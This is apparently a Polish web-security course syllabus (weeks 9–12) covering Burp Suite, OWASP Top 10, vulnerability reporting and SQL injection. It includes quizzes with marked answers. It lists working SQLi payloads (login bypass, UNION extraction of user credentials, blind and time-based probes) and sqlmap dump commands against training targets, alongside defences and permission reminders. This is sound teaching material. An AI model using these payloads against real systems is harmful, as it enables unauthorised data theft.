# Tydzień 9: Burp Suite i OWASP Top 10
pojęcia: proxy przechwytujące, Burp (Proxy, Repeater, Intruder, Decoder), zakres (scope), przechwytywanie żądań, OWASP Top 10, mapowanie aplikacji
film: PortSwigger — getting started with Burp Suite | https://www.youtube.com/results?search_query=portswigger+burp+suite+getting+started
projekt: Ściąga „Burp Suite” (`20-Sciagi/burp.md`) + konfiguracja środowiska do testów web

## Pon: Konfiguracja Burp Suite
cel: Masz Burpa z przeglądarką, przechwytujesz i modyfikujesz żądania.
### Blok 1
1. Burp Community jest w Kali (`burpsuite`). Uruchom, „Temporary project”, „Use Burp defaults”.
2. Zakładka Proxy → Intercept. Otwórz wbudowaną przeglądarkę Burpa („Open Browser”) — ma już ustawione proxy i certyfikat.
3. Wejdź na `http://testphp.vulnweb.com` (legalny cel treningowy Acunetix). Przechwyć żądanie, kliknij „Forward”, obejrzyj je.
### Blok 2
1. Wyślij żądanie do Repeatera (`Ctrl+R`). Zmień parametr, kliknij „Send”, porównaj odpowiedzi.
2. Ustaw scope: Target → prawy klik na host → „Add to scope”, zaznacz „show only in-scope”. Dzięki temu nie zaśmiecasz historii.
3. HTTP history (Proxy → HTTP history): przejrzyj wszystkie żądania, które zrobiła przeglądarka.
### Źródła
- kurs: PortSwigger — Burp Suite basics | https://portswigger.net/burp/documentation/desktop/getting-started
- lab: TryHackMe — Burp Suite: The Basics (darmowy) | https://tryhackme.com/room/burpsuitebasics
- narzędzie: testphp.vulnweb.com (legalny cel) | http://testphp.vulnweb.com
### Zapamiętaj
- Repeater to Twoje główne narzędzie: wyślij, zmień, wyślij ponownie, porównaj.
- Scope ogranicza Burpa do celów, które wolno testować — ustaw go zawsze.
### Zanotuj
- Ściąga Burp: do czego służy Proxy, Repeater, Intruder, Decoder, Comparer.
### Pytania
- zamknięte: Chcesz wielokrotnie zmieniać jeden parametr i porównywać odpowiedzi. Którego narzędzia Burpa użyjesz?
  - Repeater *
  - Intercept
  - Decoder
  - Target
  - wyjaśnienie: Repeater wysyła to samo żądanie tyle razy, ile chcesz, po każdej zmianie. Intercept tylko zatrzymuje ruch w locie.
  - po: Blok 2
- otwarte: Po co ustawiać scope w Burpie?
  - odpowiedź: Żeby pracować tylko na celach, które wolno testować, i nie zaśmiecać historii cudzymi domenami. Chroni też przed przypadkowym wysłaniem ataku poza zakres.
  - po: Blok 2

## Wt: Repeater, Intruder i Decoder
cel: Automatyzujesz wysyłanie wielu żądań i kodujesz/dekodujesz dane w Burpie.
### Blok 1
1. Przejdź labę „Apprentice” PortSwiggera do rozgrzewki (np. z sekcji „Access control” — prosty IDOR), używając wyłącznie Repeatera.
2. Comparer: wyślij dwie odpowiedzi do Comparera i zobacz różnice słowo po słowie.
### Blok 2
1. Intruder (w Community jest spowolniony — to wystarczy do nauki): zaznacz parametr jako pozycję, typ ataku „Sniper”, wczytaj krótką listę i uruchom.
2. Sortuj wyniki po długości odpowiedzi i statusie — tak znajdujesz „inną” odpowiedź (np. udane logowanie).
3. Decoder/Inspector: zakoduj i odkoduj base64, URL, HTML. Porównaj z CyberChef.
### Źródła
- lab: PortSwigger Web Security Academy (darmowe labki) | https://portswigger.net/web-security
- docs: Burp Intruder | https://portswigger.net/burp/documentation/desktop/tools/intruder
- lab: TryHackMe — Burp Suite: Repeater | https://tryhackme.com/room/burpsuiterepeater
### Zapamiętaj
- Intruder Sniper = jedna lista, jedna pozycja; świetny do zgadywania wartości i fuzzingu.
- Różnice w długości/statusie odpowiedzi zdradzają udany atak.
### Zanotuj
- Typy ataków Intrudera (Sniper, Battering ram, Pitchfork, Cluster bomb) w jednym zdaniu każdy.
### Pytania
- zamknięte: Intruder wysłał 500 haseł. Wszystkie odpowiedzi mają 3120 bajtów i status 200, jedna ma status 302. Co to sugeruje?
  - Ta jedna próba prawdopodobnie zalogowała się poprawnie *
  - Serwer zablokował Twój adres po zbyt wielu próbach
  - Ta próba była błędna, reszta się udała
  - Nic, bo o wyniku logowania decyduje tylko długość odpowiedzi
  - wyjaśnienie: Szukasz odpowiedzi innej niż reszta. Przekierowanie po logowaniu to typowy znak sukcesu — potwierdź ręcznie.
  - po: Blok 2
- zamknięte: Który typ ataku Intrudera sprawdza każdą kombinację dwóch list (loginy × hasła)?
  - Cluster bomb *
  - Sniper
  - Battering ram
  - Pitchfork
  - wyjaśnienie: Pitchfork bierze pary „po kolei” (1. login z 1. hasłem). Cluster bomb robi pełny iloczyn list.
  - po: Blok 2

## Śr: Skrypt — proxy i powtarzalne żądania
cel: Łączysz Pythona z Burpem i rozumiesz, jak programowo wysyłać żądania przez proxy.
### Blok 1
1. W `requests` przepuść ruch przez Burpa: `proxies={"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}`, `verify=False`.
2. Wyślij żądanie do testphp.vulnweb.com i zobacz je w HTTP history Burpa. Teraz możesz debugować własne skrypty, podglądając je w Burpie.
### Blok 2
1. Napisz `req.py`, który wysyła to samo żądanie z listą wartości parametru i wypisuje status + długość odpowiedzi (własny mini-Intruder).
2. Dodaj `time.sleep`, żeby nie zalewać celu, i nagłówek `User-Agent` opisujący, że to test.
### Źródła
- docs: Requests — proxy | https://requests.readthedocs.io/en/latest/user/advanced/#proxies
- narzędzie: testphp.vulnweb.com | http://testphp.vulnweb.com
- docs: HackTricks — Web pentesting methodology | https://hacktricks.wiki/en/pentesting-web/web-vulnerabilities-methodology.html
### Zapamiętaj
- Przepuszczanie skryptów przez Burpa to najszybszy sposób na zrozumienie, co naprawdę wysyłają.
- Zawsze dawaj przerwy między żądaniami i nagłówek identyfikujący test.
### Zanotuj
- Szablon `req.py` z proxy do Burpa.
### Pytania
- otwarte: Po co przepuszczać własny skrypt w Pythonie przez Burpa?
  - odpowiedź: Widzę dokładnie, co skrypt wysyła i co dostaje, mogę wysłać żądanie do Repeatera i znaleźć błąd bez zgadywania.
  - po: Blok 1

## Czw: OWASP Top 10 — mapa terenu
cel: Znasz 10 kategorii OWASP i potrafisz przypisać do nich konkretne podatności.
### Blok 1
1. Przeczytaj [OWASP Top 10](https://owasp.org/www-project-top-ten/) — po jednym akapicie na kategorię (A01–A10). Ucz się z aktualnej listy **2025** ([lista 2025](https://owasp.org/Top10/2025/)); starsze laby i poradniki używają numeracji **2021**, więc ten sam błąd może mieć tam inny numer.
2. Dla każdej kategorii zapisz: nazwa, jedno zdanie „na czym polega”, jeden przykład. To Twoja mapa na cały etap 2.
3. Zapamiętaj 3 zmiany z 2025: SSRF wchłonięte do A01 (Broken Access Control), Security Misconfiguration awansowało na A02, a Injection (w tym XSS) spadło z A03 na A05. Dochodzą Software Supply Chain Failures (A03) i Mishandling of Exceptional Conditions (A10).
### Blok 2
1. Otwórz Juice Shop i tablicę wyników — wyzwania są oznaczone kategoriami OWASP. Zobacz, jak teoria mapuje się na praktykę.
2. Rozwiąż 3 wyzwania 1★ z różnych kategorii i dopisz je do swojej mapy.
### Źródła
- docs: OWASP Top 10 | https://owasp.org/www-project-top-ten/
- docs: OWASP WSTG (przewodnik testowania) | https://owasp.org/www-project-web-security-testing-guide/
- ctf: OWASP Juice Shop | https://owasp.org/www-project-juice-shop/
### Zapamiętaj
- A01 Broken Access Control i Injection (A05 na liście 2025, wcześniej A03) to najczęstsze źródła realnych zgłoszeń.
- OWASP Top 10 to język, którym opiszesz znaleziska w raporcie i zgłoszeniu bug bounty.
### Zanotuj
- Mapa OWASP Top 10: 10 kategorii, po jednym zdaniu i przykładzie.
### Pytania
- zamknięte: Zmieniasz w adresie `/faktura?id=100` na `101` i widzisz cudzą fakturę. Która to kategoria OWASP Top 10?
  - Broken Access Control (A01) *
  - Injection
  - Cryptographic Failures
  - Security Misconfiguration
  - wyjaśnienie: To IDOR — brak sprawdzenia, czy zasób należy do Ciebie. Kontrola dostępu jest na 1. miejscu listy.
  - po: Blok 1
- zamknięte: Które zdanie o OWASP Top 10 jest prawdziwe?
  - To lista kategorii najważniejszych ryzyk, a nie pełna lista testów *
  - To lista 10 najnowszych exploitów
  - To norma prawna w UE, którą musi spełnić każda aplikacja
  - To gwarancja: aplikacja bez tych dziesięciu błędów jest bezpieczna
  - wyjaśnienie: Do pełnego testu służy WSTG. Top 10 daje wspólny język do opisywania znalezisk.

## Sob: Pełne mapowanie aplikacji
cel: Przeprowadzasz systematyczny rekonesans aplikacji webowej od zera.
### Blok 1
1. Cel: Juice Shop lub testphp.vulnweb.com. Przejdź całą aplikację ręcznie, klikając wszystko — Burp zbiera mapę w Target → Site map.
2. Zidentyfikuj: technologie (Wappalyzer albo nagłówki), punkty wejścia (formularze, parametry URL, API), role (gość, user, admin).
### Blok 2
1. Odkryj ukryte ścieżki: `ffuf -u http://CEL/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt`.
2. Znajdź API: w DevTools → Network filtruj XHR/Fetch. Zapisz endpointy i metody.
### Blok 3
1. Zbuduj „mapę ataku”: tabela endpoint → metoda → parametry → rola → możliwe podatności do sprawdzenia w kolejnych tygodniach.
2. Oznacz 3 najciekawsze miejsca (np. upload, logowanie, parametr `id`) jako priorytety.
### Blok 4
1. Dokończ mapę i zapisz ją w notatce powiązanej z tym tygodniem.
2. Jeśli zostało Ci czas: rozwiąż jedno dodatkowe wyzwanie 1★ w Juice Shop i dopisz je do mapy OWASP.
### Źródła
- docs: OWASP WSTG — Information Gathering | https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/01-Information_Gathering/
- narzędzie: SecLists | https://github.com/danielmiessler/SecLists
- narzędzie: Wappalyzer | https://www.wappalyzer.com
### Zapamiętaj
- Dobry test zaczyna się od pełnej mapy: każdy parametr to potencjalny punkt wejścia.
- Nowoczesne aplikacje to front + API — testuj jedno i drugie.
### Zanotuj
- Szablon „mapy ataku” aplikacji (endpoint, metoda, parametry, rola, co sprawdzić).
### Pytania
- zamknięte: Gdzie w przeglądarce najszybciej znajdziesz endpointy API używane przez stronę?
  - DevTools → Network, filtr Fetch/XHR *
  - DevTools → Elements, wyszukiwanie „api”
  - Ctrl+U (źródło strony)
  - Zakładka Storage
  - wyjaśnienie: Nowoczesne strony pobierają dane w tle. Filtr Fetch/XHR pokazuje te żądania razem z metodą i parametrami.
  - po: Blok 2

# Tydzień 10: Burp Suite i OWASP Top 10 — pogłębienie
pojęcia: rozszerzenia Burpa, BApp Store, macro i sesje, match & replace, Logger, konfiguracja skanera, metodyka WSTG, severity i CVSS
film: Burp Suite tips & tricks | https://www.youtube.com/results?search_query=burp+suite+tips+and+tricks
projekt: Pierwszy mini-raport jednej podatności (szablon: opis, kroki, wpływ, naprawa) w `30-Writeupy`

## Pon: Rozszerzenia i wygoda pracy
cel: Dostosowujesz Burpa pod siebie i korzystasz z rozszerzeń społeczności.
### Blok 1
1. BApp Store (Extensions): zainstaluj „Logger++”, „Autorize”, „Param Miner” (potrzebny Jython dla niektórych — ustaw w Settings).
2. Match & Replace (Proxy settings): automatycznie podmieniaj np. User-Agent w każdym żądaniu.
### Blok 2
1. Autorize: narzędzie do testowania kontroli dostępu — zapiszesz sesję usera i sprawdzisz, co widzi admin. Wrócisz do niego w tygodniu 15.
2. Param Miner: szuka ukrytych parametrów. Uruchom na jednym endpoincie i zobacz, co znajdzie.
### Źródła
- docs: Burp BApp Store | https://portswigger.net/bappstore
- narzędzie: Autorize | https://github.com/PortSwigger/autorize
- lab: TryHackMe — Burp Suite: Extensions | https://tryhackme.com/room/burpsuiteextensions
### Zapamiętaj
- Autorize i Param Miner oszczędzają godziny przy kontroli dostępu i ukrytych parametrach.
- Match & Replace utrzymuje spójne nagłówki w całej sesji testowej.
### Zanotuj
- Lista 3 rozszerzeń, które instalujesz zawsze, i do czego służą.
### Pytania
- zamknięte: Do czego służy rozszerzenie Autorize?
  - Powtarza żądania z sesją innego użytkownika, żeby wykryć brak kontroli dostępu *
  - Loguje Cię automatycznie do aplikacji, gdy sesja wygaśnie w trakcie skanowania
  - Łamie tokeny JWT
  - Szuka podatności XSS
  - wyjaśnienie: Klikasz jako admin, a Autorize w tle sprawdza, czy zwykłe konto dostałoby to samo.
  - po: Blok 2

## Wt: Metodyka WSTG w praktyce
cel: Pracujesz według przewodnika OWASP, a nie „na czuja”.
### Blok 1
1. Otwórz [WSTG](https://owasp.org/www-project-web-security-testing-guide/) i przejrzyj spis treści: to lista wszystkiego, co można przetestować.
2. Wybierz rozdział „Authentication Testing” i przejdź jego checklistę na Juice Shop.
### Blok 2
1. Dla każdego testu z checklisty zapisz: co sprawdzałeś, wynik, dowód. To zalążek metodyki, której użyjesz w bug bounty.
2. Porównaj swoją metodę z [wersją kieszonkową WSTG Checklist](https://github.com/tanprathan/OWASP-Testing-Checklist).
### Źródła
- docs: OWASP WSTG | https://owasp.org/www-project-web-security-testing-guide/
- docs: WSTG Checklist | https://github.com/tanprathan/OWASP-Testing-Checklist
- ctf: OWASP Juice Shop | https://owasp.org/www-project-juice-shop/
### Zapamiętaj
- Metodyka = checklista, dzięki której nic nie pomijasz i każdy test ma dowód.
- WSTG to darmowy, kompletny spis testów dla aplikacji webowych.
### Zanotuj
- Twoja skrócona checklista testowania (10–15 punktów na start).
### Pytania
- otwarte: Co daje praca według WSTG zamiast „na czuja”?
  - odpowiedź: Pełną listę testów, więc niczego nie pominę, oraz dowód dla każdego z nich: co sprawdziłem, jak i z jakim wynikiem. Klient widzi też to, co jest w porządku.

## Śr: Severity, CVSS i wpływ
cel: Oceniasz, jak groźna jest podatność, i opisujesz jej wpływ językiem biznesu.
### Blok 1
1. Przeczytaj, jak liczy się [CVSS](https://www.first.org/cvss/calculator/3.1). Policz wektor dla przykładu: SQLi bez logowania dający dane z bazy.
2. Zapisz różnicę: severity techniczne (CVSS) vs wpływ biznesowy (co traci firma).
### Blok 2
1. Weź jedną podatność z Juice Shop i napisz mini-raport: tytuł, severity, opis, kroki odtworzenia, wpływ, rekomendacja naprawy.
2. Użyj szablonu, który rozwiniesz w etapie bug bounty i w raporcie na egzamin.
### Źródła
- narzędzie: Kalkulator CVSS 3.1 | https://www.first.org/cvss/calculator/3.1
- docs: Jak pisać dobre raporty (Intigriti) | https://www.intigriti.com/researchers/blog
- artykuł: Bugcrowd VRT (klasyfikacja podatności) | https://bugcrowd.com/vulnerability-rating-taxonomy
### Zapamiętaj
- Raport wart pieniędzy opisuje wpływ, nie tylko technikę: „co atakujący może zrobić firmie”.
- CVSS daje wspólną skalę, ale kontekst biznesowy bywa ważniejszy.
### Zanotuj
- Szablon mini-raportu podatności.
### Pytania
- zamknięte: Ta sama podatność ma CVSS 9.8, ale dotyczy testowego serwera bez danych. Co wpisujesz w raporcie?
  - Wysoki wynik techniczny i osobno niski wpływ biznesowy *
  - Tylko CVSS 9.8, bo kontekst nie należy do zadań testera
  - Nic, bo serwer testowy nie wchodzi do raportu
  - CVSS 0, bo nie ma danych
  - wyjaśnienie: CVSS mierzy technikę. O priorytecie naprawy decyduje kontekst: co firma realnie traci.
  - po: Blok 1
- otwarte: Jakie elementy ma mieć dobry opis podatności w raporcie?
  - odpowiedź: Tytuł, waga (severity), miejsce, opis, kroki odtworzenia z żądaniami, dowód, wpływ na firmę i rekomendacja naprawy.
  - po: Blok 2

## Czw: Praktyka — seria labów Apprentice
cel: Rozwiązujesz kilka prostych labów PortSwiggera, żeby wejść w rytm.
### Blok 1
1. PortSwigger → wybierz 2 labki „Apprentice” z kategorii, której jeszcze nie znasz (np. „Business logic” albo „Information disclosure”).
2. Rozwiąż je, dokumentując kroki w Burpie (zrzuty żądań z Repeatera).
### Blok 2
1. Trzecia labka Apprentice z innej kategorii.
2. Dla każdej zapisz: kategoria OWASP, na czym polegał błąd, jak się bronić.
### Źródła
- lab: PortSwigger — All labs | https://portswigger.net/web-security/all-labs
- docs: PortSwigger — Information disclosure | https://portswigger.net/web-security/information-disclosure
- docs: PortSwigger — Business logic | https://portswigger.net/web-security/logic-flaws
### Zapamiętaj
- Labki Apprentice budują nawyk: zawsze dokumentuj żądanie, które wykonało atak.
- Information disclosure (komunikaty błędów, pliki kopii) to łatwe, częste zgłoszenia.
### Zanotuj
- Rozwiązania 3 labów z kategorią i obroną.
### Pytania
- zamknięte: Strona przy błędzie pokazuje pełny stack trace z wersją frameworka i ścieżkami. Co to za problem?
  - Information disclosure — ułatwia dobranie ataku *
  - SQL injection
  - Nic, to zwykła pomoc dla użytkownika i programisty
  - Broken Access Control
  - wyjaśnienie: Samo w sobie ma zwykle niską wagę, ale daje mapę: wersje, ścieżki, nazwy tabel.

## Sob: Rekonesans + jedna pełna podatność
cel: Łączysz rekonesans, znalezienie podatności i raport w jednym przejściu.
### Blok 1
1. Na testphp.vulnweb.com albo Juice Shop przeprowadź rekonesans (site map, ukryte ścieżki, parametry).
2. Wybierz jeden punkt wejścia i doprowadź do działającej podatności (dowolnej z poznanych).
### Blok 2
1. Napisz pełny mini-raport tej podatności według swojego szablonu.
2. Sprawdź „Umiem po tygodniu”: skonfigurowany Burp, znasz OWASP Top 10, umiesz opisać podatność.
### Blok 3
1. Uporządkuj ściągę Burp i mapę OWASP. Dopisz pojęcia do powtórki.
### Źródła
- narzędzie: testphp.vulnweb.com | http://testphp.vulnweb.com
- ctf: OWASP Juice Shop | https://owasp.org/www-project-juice-shop/
- docs: OWASP WSTG | https://owasp.org/www-project-web-security-testing-guide/
### Zapamiętaj
- Cały łańcuch: rekonesans → podatność → raport. Tak wygląda prawdziwa praca.
- Jeden dobrze opisany błąd wart jest więcej niż dziesięć „znalazłem, ale nie umiem opisać”.
### Zanotuj
- Twój pierwszy pełny mini-raport (link w Portfolio).
### Pytania
- otwarte: Dlaczego jeden dobrze opisany błąd jest wart więcej niż dziesięć nieopisanych?
  - odpowiedź: Bo zespół może go odtworzyć i naprawić. Klient płaci za raport, na podstawie którego coś zmieni, a nie za samą listę „coś tu nie działa”.

# Tydzień 11: SQL injection
pojęcia: baza SQL, zapytanie SELECT, SQLi, UNION, kolumny i typy, information_schema, komentarze SQL, error-based, instrukcje przygotowane (ochrona)
film: PortSwigger — SQL injection | https://www.youtube.com/results?search_query=portswigger+sql+injection+tutorial
projekt: Writeup wszystkich rozwiązanych labów SQLi + sekcja ściągi „SQLi payloady”

## Pon: Jak działa SQL i skąd bierze się SQLi
cel: Rozumiesz zapytania SQL i mechanizm wstrzyknięcia.
### Blok 1
1. Powtórz SQL: `SELECT * FROM users WHERE username='admin'`. Zobacz, co się stanie, gdy `username` to dane użytkownika wklejone bez ochrony.
2. Przeczytaj [PortSwigger — SQL injection](https://portswigger.net/web-security/sql-injection) (wstęp i „confirming SQLi”).
### Blok 2
1. Labka „SQL injection vulnerability in WHERE clause allowing retrieval of hidden data”: wstrzyknij `' OR 1=1 --`.
2. Labka logowania: `administrator'--` jako nazwa użytkownika. Prześledź w kodzie (opis labki), dlaczego `--` wyłącza sprawdzanie hasła.
3. Zapisz, czym jest „kontekst”: Twoje dane przerywają napis (`'`) i stają się częścią zapytania.
### Źródła
- docs: PortSwigger — SQL injection | https://portswigger.net/web-security/sql-injection
- lab: PortSwigger — SQLi labs (darmowe) | https://portswigger.net/web-security/sql-injection#sql-injection-labs
- docs: PortSwigger — SQLi cheat sheet | https://portswigger.net/web-security/sql-injection/cheat-sheet
### Zapamiętaj
- SQLi powstaje, gdy dane użytkownika trafiają do zapytania jako kod, a nie jako wartość.
- `'--` kończy napis i komentuje resztę zapytania — stąd obejście logowania.
### Zanotuj
- Mechanizm SQLi własnymi słowami + 3 pierwsze payloady.
### Pytania
- zamknięte: Zapytanie to `… WHERE login='X' AND haslo='Y'`. Co robi wpisanie loginu `administrator'--`?
  - Zamyka napis i zamienia resztę (sprawdzenie hasła) w komentarz *
  - Usuwa konto administratora
  - Zgaduje hasło administratora
  - Powoduje błąd i nic więcej
  - wyjaśnienie: `'` kończy napis, `--` zaczyna komentarz SQL. Zostaje samo `WHERE login='administrator'`.
  - po: Blok 2
- otwarte: Skąd bierze się SQL injection?
  - odpowiedź: Z wklejania danych użytkownika do tekstu zapytania. Baza nie odróżnia wtedy danych od poleceń, więc odpowiednio dobrany tekst staje się kodem SQL.

## Wt: UNION i wyciąganie danych
cel: Używasz ataku UNION, żeby wyciągnąć dane z innych tabel.
### Blok 1
1. Ustal liczbę kolumn: `' ORDER BY 1--`, `2--`, ... aż błąd, albo `' UNION SELECT NULL--`, `NULL,NULL--`.
2. Znajdź kolumny tekstowe: `' UNION SELECT 'a',NULL--`.
### Blok 2
1. Wyciągnij wersję bazy: `' UNION SELECT @@version,NULL--` (MySQL/MSSQL) lub `version()` (PostgreSQL).
2. Wylistuj tabele i kolumny z `information_schema.tables` / `information_schema.columns`.
3. Wyciągnij loginy i hasła: `' UNION SELECT username, password FROM users--`. Rozwiąż odpowiednie labki Practitioner.
### Źródła
- docs: PortSwigger — UNION attacks | https://portswigger.net/web-security/sql-injection/union-attacks
- docs: PortSwigger — examining the database | https://portswigger.net/web-security/sql-injection/examining-the-database
- docs: PayloadsAllTheThings — SQLi | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
### Zapamiętaj
- UNION wymaga tej samej liczby kolumn i zgodnych typów — stąd `ORDER BY`/`NULL`.
- `information_schema` to mapa bazy: tabele i kolumny.
### Zanotuj
- Procedura UNION: liczba kolumn → typy → information_schema → dane.
### Pytania
- zamknięte: `' ORDER BY 3--` działa, a `' ORDER BY 4--` daje błąd. Ile kolumn zwraca zapytanie?
  - 3 *
  - 4
  - 7
  - Nie da się tego określić
  - wyjaśnienie: `ORDER BY n` sortuje po n-tej kolumnie. Błąd przy 4 = czwartej kolumny nie ma. UNION musi mieć dokładnie 3.
  - po: Blok 1
- zamknięte: Skąd weźmiesz nazwy tabel i kolumn w MySQL lub PostgreSQL?
  - Z `information_schema` *
  - Z `/etc/passwd`
  - Z nagłówka `Server`
  - Z `robots.txt`
  - wyjaśnienie: `information_schema.tables` i `information_schema.columns` to spis zawartości bazy. Oracle ma `all_tables`.
  - po: Blok 2

## Śr: Automatyzacja i sqlmap (ze zrozumieniem)
cel: Piszesz prosty skrypt do SQLi i rozumiesz, co robi sqlmap pod spodem.
### Blok 1
1. Najpierw ręcznie w Pythonie: wyślij `requests.get(url, params={"id": "1' UNION SELECT ..."})` i parsuj odpowiedź.
2. Zrozum, dlaczego ręczne wstrzyknięcie buduje intuicję, a narzędzie tylko przyspiesza.
### Blok 2
1. sqlmap na CELU TRENINGOWYM (testphp.vulnweb.com): `sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch`.
2. Rozbuduj: `--dbs`, potem `-D baza --tables`, `-T tabela --dump`. Czytaj, jaką techniką sqlmap potwierdził podatność.
3. Zasada: sqlmap uruchamiasz tylko na celach z wyraźną zgodą (laby, własne, programy bug bounty w zakresie).
### Źródła
- narzędzie: sqlmap | https://sqlmap.org
- narzędzie: testphp.vulnweb.com | http://testphp.vulnweb.com
- docs: sqlmap — usage | https://github.com/sqlmapproject/sqlmap/wiki/Usage
### Zapamiętaj
- Najpierw rozumiesz atak ręcznie, dopiero potem używasz narzędzia — inaczej nie opiszesz go w raporcie.
- sqlmap testuje wiele technik; `--batch` przyjmuje domyślne odpowiedzi.
### Zanotuj
- Podstawowe flagi sqlmap i co robią.
### Pytania
- komenda: Uruchom sqlmap na celu treningowym `http://testphp.vulnweb.com/listproducts.php?cat=1`, bez pytań, i wylistuj bazy danych.
  - odpowiedź: sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch --dbs
  - akceptuj: sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --dbs --batch || sqlmap -u 'http://testphp.vulnweb.com/listproducts.php?cat=1' --batch --dbs || sqlmap -u 'http://testphp.vulnweb.com/listproducts.php?cat=1' --dbs --batch || sqlmap -u http://testphp.vulnweb.com/listproducts.php?cat=1 --batch --dbs || sqlmap -u http://testphp.vulnweb.com/listproducts.php?cat=1 --dbs --batch
  - wyjaśnienie: `--batch` przyjmuje domyślne odpowiedzi, `--dbs` listuje bazy. Tylko na celach ze zgodą.
  - po: Blok 2

## Czw: Blind SQL injection
cel: Wyciągasz dane, gdy aplikacja nie pokazuje wyniku zapytania.
### Blok 1
1. Blind boolean: strona zachowuje się różnie dla prawdy i fałszu. Payload: `' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a`.
2. Rozwiąż labkę „Blind SQL injection with conditional responses”. Zautomatyzuj zgadywanie znak po znaku w Pythonie (to wyszukiwanie binarne z tygodnia 5).
### Blok 2
1. Blind time-based: `'; IF (warunek) WAITFOR DELAY '0:0:5'--` (MSSQL) albo `' AND SLEEP(5)--` (MySQL). Mierz czas odpowiedzi.
2. Rozwiąż labkę time-based. Zapisz, kiedy używasz boolean, a kiedy time-based.
### Źródła
- docs: PortSwigger — Blind SQLi | https://portswigger.net/web-security/sql-injection/blind
- docs: PayloadsAllTheThings — SQLi (blind) | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
- film: Blind SQLi wytłumaczone | https://www.youtube.com/results?search_query=blind+sql+injection+explained
### Zapamiętaj
- Blind SQLi = tysiące pytań tak/nie. Bez automatyzacji nie do wykonania.
- Time-based używasz, gdy nawet zachowanie strony się nie zmienia (tylko czas).
### Zanotuj
- Skrypt do blind boolean SQLi z komentarzami.
### Pytania
- zamknięte: Strona zawsze wygląda tak samo, niezależnie od wyniku zapytania. Jakiej techniki SQLi użyjesz?
  - Time-based: `SLEEP` / `WAITFOR DELAY` i pomiar czasu *
  - UNION
  - Error-based
  - Boolean-based
  - wyjaśnienie: Gdy treść się nie zmienia, zostaje czas odpowiedzi jako kanał „tak/nie”.
  - po: Blok 2
- zamknięte: Co sprawdza payload `' AND SUBSTRING(haslo,1,1)='a`?
  - Czy pierwszy znak hasła to „a” *
  - Czy hasło ma 1 znak
  - Czy hasło zawiera „a”
  - Zmienia pierwszy znak hasła na „a”
  - wyjaśnienie: `SUBSTRING(tekst, od, ile)`. Strona zachowa się inaczej dla prawdy i fałszu — tak zgadujesz znak po znaku.
  - po: Blok 1

## Sob: Obrona i pełne labki
cel: Wiesz, jak zapobiegać SQLi, i masz komplet labów Practitioner.
### Blok 1
1. Przeczytaj o obronie: instrukcje przygotowane (prepared statements / parametryzacja), ORM, zasada najmniejszych uprawnień bazy.
2. Napisz w notatce przykład podatnego i bezpiecznego kodu (np. Python + sqlite3 z `?`).
### Blok 2
1. Dokończ pozostałe labki SQLi z PortSwiggera (różne konteksty: cookie, nagłówek, kolejność).
### Blok 3
1. Sprawdź „Umiem po tygodniu”: przechodzisz labki SQLi i tłumaczysz UNION oraz blind.
2. Uzupełnij ściągę payloadów SQLi (per baza: MySQL, PostgreSQL, MSSQL).
### Źródła
- docs: PortSwigger — SQLi prevention | https://portswigger.net/web-security/sql-injection#how-to-prevent-sql-injection
- docs: OWASP — SQLi Prevention Cheat Sheet | https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
- lab: PortSwigger — SQLi labs | https://portswigger.net/web-security/sql-injection
### Zapamiętaj
- Jedyna solidna obrona to parametryzacja (prepared statements) — nie filtrowanie znaków.
- Konto bazy dla aplikacji powinno mieć minimalne uprawnienia.
### Zanotuj
- Przykład kodu podatnego vs bezpiecznego.
- Ściąga payloadów SQLi per silnik bazy.
### Pytania
- zamknięte: Która obrona usuwa SQL injection u źródła?
  - Zapytania z parametrami (prepared statements) *
  - Blokowanie znaku apostrofu
  - WAF przed aplikacją
  - Ukrywanie komunikatów o błędach
  - wyjaśnienie: Parametry idą do bazy osobno, więc nigdy nie staną się kodem. Reszta tylko utrudnia atak.
  - po: Blok 1

# Tydzień 12: SQL injection — pogłębienie i raport
pojęcia: SQLi w różnych kontekstach, drugorzędowy SQLi (second-order), WAF i obejścia, out-of-band, raport, naprawa, odpowiedzialne zgłaszanie
film: SQLi — zaawansowane techniki | https://www.youtube.com/results?search_query=advanced+sql+injection+techniques
projekt: Pełny raport jednej podatności SQLi (gotowy do portfolio) + dopracowana ściąga

## Pon: SQLi w nietypowych miejscach
cel: Znajdujesz SQLi poza oczywistym parametrem `id`.
### Blok 1
1. Konteksty: nagłówek `User-Agent`, `Referer`, ciasteczko, pole JSON w API, `ORDER BY`. Rozwiąż labkę, gdzie wstrzyknięcie jest w ciasteczku.
2. Zapisz: każdy punkt, w którym Twoje dane trafiają do bazy, to kandydat na SQLi.
### Blok 2
1. Second-order SQLi: dane zapisane teraz, wykonane później (np. przy wyświetlaniu profilu). Przeczytaj opis i prześledź przykład.
2. Zanotuj, dlaczego filtr tylko na wejściu nie wystarcza, gdy dane wracają z bazy.
### Źródła
- docs: PortSwigger — SQLi cheat sheet | https://portswigger.net/web-security/sql-injection/cheat-sheet
- docs: HackTricks — SQL injection | https://book.hacktricks.wiki/en/pentesting-web/sql-injection/index.html
- docs: PayloadsAllTheThings — SQLi | https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
### Zapamiętaj
- SQLi szukaj w każdym wejściu: nagłówki, ciasteczka, JSON, `ORDER BY`.
- Second-order: dane są bezpieczne przy zapisie, groźne przy użyciu.
### Zanotuj
- Lista kontekstów SQLi do sprawdzania.
### Pytania
- otwarte: Czym jest SQL injection drugiego rzędu (second-order)?
  - odpowiedź: Złośliwy tekst zostaje bezpiecznie zapisany w bazie, a wykonuje się dopiero później, gdy inna część aplikacji wklei go do kolejnego zapytania.
  - po: Blok 2
- zamknięte: Które miejsce może być podatne na SQLi?
  - Każde, z którego dane trafiają do bazy: nagłówek, ciasteczko, JSON, sortowanie *
  - Tylko parametry w adresie URL
  - Tylko formularz logowania
  - Tylko pola tekstowe widoczne na stronie
